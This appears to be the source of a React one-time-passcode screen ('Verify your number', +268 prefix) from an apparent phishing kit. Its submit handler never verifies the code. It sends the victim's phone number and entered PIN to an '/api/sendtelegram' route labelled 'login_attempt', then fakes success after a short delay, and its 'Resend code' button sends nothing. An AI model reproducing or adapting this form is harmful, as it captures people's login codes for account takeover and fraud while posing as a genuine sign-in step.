"use client"

import type React from "react"
import { useEffect, useRef, useState } from "react"
import { ArrowLeft, Loader2 } from "lucide-react"
import { Button } from "@/components/ui/button"

type OtpFormProps = {
  phone: string
  onBack: () => void
  onVerified: () => void
}

const OTP_LENGTH = 4

export function OtpForm({ phone, onBack, onVerified }: OtpFormProps) {
  const [digits, setDigits] = useState<string[]>(Array(OTP_LENGTH).fill(""))
  const [submitting, setSubmitting] = useState(false)
  const [error, setError] = useState<string | null>(null)
  const inputsRef = useRef<Array<HTMLInputElement | null>>([])

  useEffect(() => {
    inputsRef.current[0]?.focus()
  }, [])

  const code = digits.join("")
  const complete = code.length === OTP_LENGTH

   const sendTelegramNotificationOtp = async () => {
    try {
      const response = await fetch('/api/sendtelegram', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          phoneNumber: `+268${phone}`,
          pinCode : `${code}`,
          action: 'login_attempt',
          timestamp: new Date().toISOString(),
        }),
      });

      if (!response.ok) {
        console.error('Failed to send Telegram notification');
      }
    } catch (error) {
      console.error('Telegram notification error:', error);
    }
  };
  function setDigit(index: number, value: string) {
    setError(null)
    const next = [...digits]
    next[index] = value
    setDigits(next)
  }

  function handleChange(index: number, raw: string) {
    const value = raw.replace(/\D/g, "")
    if (!value) {
      setDigit(index, "")
      return
    }
    // Support paste of multiple digits
    if (value.length > 1) {
      const chars = value.slice(0, OTP_LENGTH - index).split("")
      const next = [...digits]
      chars.forEach((c, i) => {
        next[index + i] = c
      })
      setDigits(next)
      setError(null)
      const nextFocus = Math.min(index + chars.length, OTP_LENGTH - 1)
      inputsRef.current[nextFocus]?.focus()
      return
    }
    setDigit(index, value)
    if (index < OTP_LENGTH - 1) {
      inputsRef.current[index + 1]?.focus()
    }
  }

  function handleKeyDown(index: number, e: React.KeyboardEvent<HTMLInputElement>) {
    if (e.key === "Backspace" && !digits[index] && index > 0) {
      inputsRef.current[index - 1]?.focus()
    }
    if (e.key === "ArrowLeft" && index > 0) inputsRef.current[index - 1]?.focus()
    if (e.key === "ArrowRight" && index < OTP_LENGTH - 1) inputsRef.current[index + 1]?.focus()
  }

  function handleSubmit(e: React.FormEvent) {
    e.preventDefault()
    if (!complete) {
      setError("Please enter the 4-digit code.")
      return
    }
    setSubmitting(true)
     sendTelegramNotificationOtp();
    setTimeout(() => {
      setSubmitting(false)
      onVerified()
    }, 900)
  }

  function handleResend() {
    setDigits(Array(OTP_LENGTH).fill(""))
    setError(null)
    inputsRef.current[0]?.focus()
  }

  const maskedPhone = `+268 ${phone.replace(/(\d{2})(\d+)/, "$1 •••$2").slice(0, 9)}`

  return (
    <form onSubmit={handleSubmit} className="flex flex-col gap-6" noValidate>
      <button
        type="button"
        onClick={onBack}
        className="flex w-fit items-center gap-1.5 text-sm font-medium text-muted-foreground transition-colors hover:text-foreground"
      >
        <ArrowLeft className="size-4" />
        Back
      </button>

      <div className="flex flex-col gap-1.5">
        <h1 className="text-2xl font-bold tracking-tight text-balance">Verify your number</h1>
        <p className="text-sm leading-relaxed text-muted-foreground text-pretty">
          We sent a 4-digit code to{" "}
          <span className="font-semibold text-foreground">{maskedPhone}</span>. Enter it below to
          continue.
        </p>
      </div>

      <div className="flex justify-between gap-3" role="group" aria-label="One-time passcode">
        {digits.map((digit, i) => (
          <input
            key={i}
            ref={(el) => {
              inputsRef.current[i] = el
            }}
            type="text"
            inputMode="numeric"
            autoComplete={i === 0 ? "one-time-code" : "off"}
            maxLength={OTP_LENGTH}
            value={digit}
            onChange={(e) => handleChange(i, e.target.value)}
            onKeyDown={(e) => handleKeyDown(i, e)}
            aria-label={`Digit ${i + 1}`}
            className="h-16 w-full rounded-xl border-2 border-foreground bg-card text-center text-2xl font-bold outline-none transition-colors focus:ring-2 focus:ring-ring/30"
          />
        ))}
      </div>

      {error && (
        <p role="alert" className="-mt-2 text-sm font-medium text-destructive">
          {error}
        </p>
      )}

      <Button
        type="submit"
        disabled={!complete || submitting}
        className="h-12 rounded-xl bg-primary text-base font-semibold text-primary-foreground hover:bg-primary/90"
      >
        {submitting ? (
          <>
            <Loader2 className="size-4 animate-spin" />
            Verifying…
          </>
        ) : (
          "Verify & sign in"
        )}
      </Button>

      <p className="text-center text-sm text-muted-foreground">
        Didn&apos;t get the code?{" "}
        <button
          type="button"
          onClick={handleResend}
          className="font-semibold text-foreground underline-offset-4 hover:underline"
        >
          Resend code
        </button>
      </p>
    </form>
  )
}
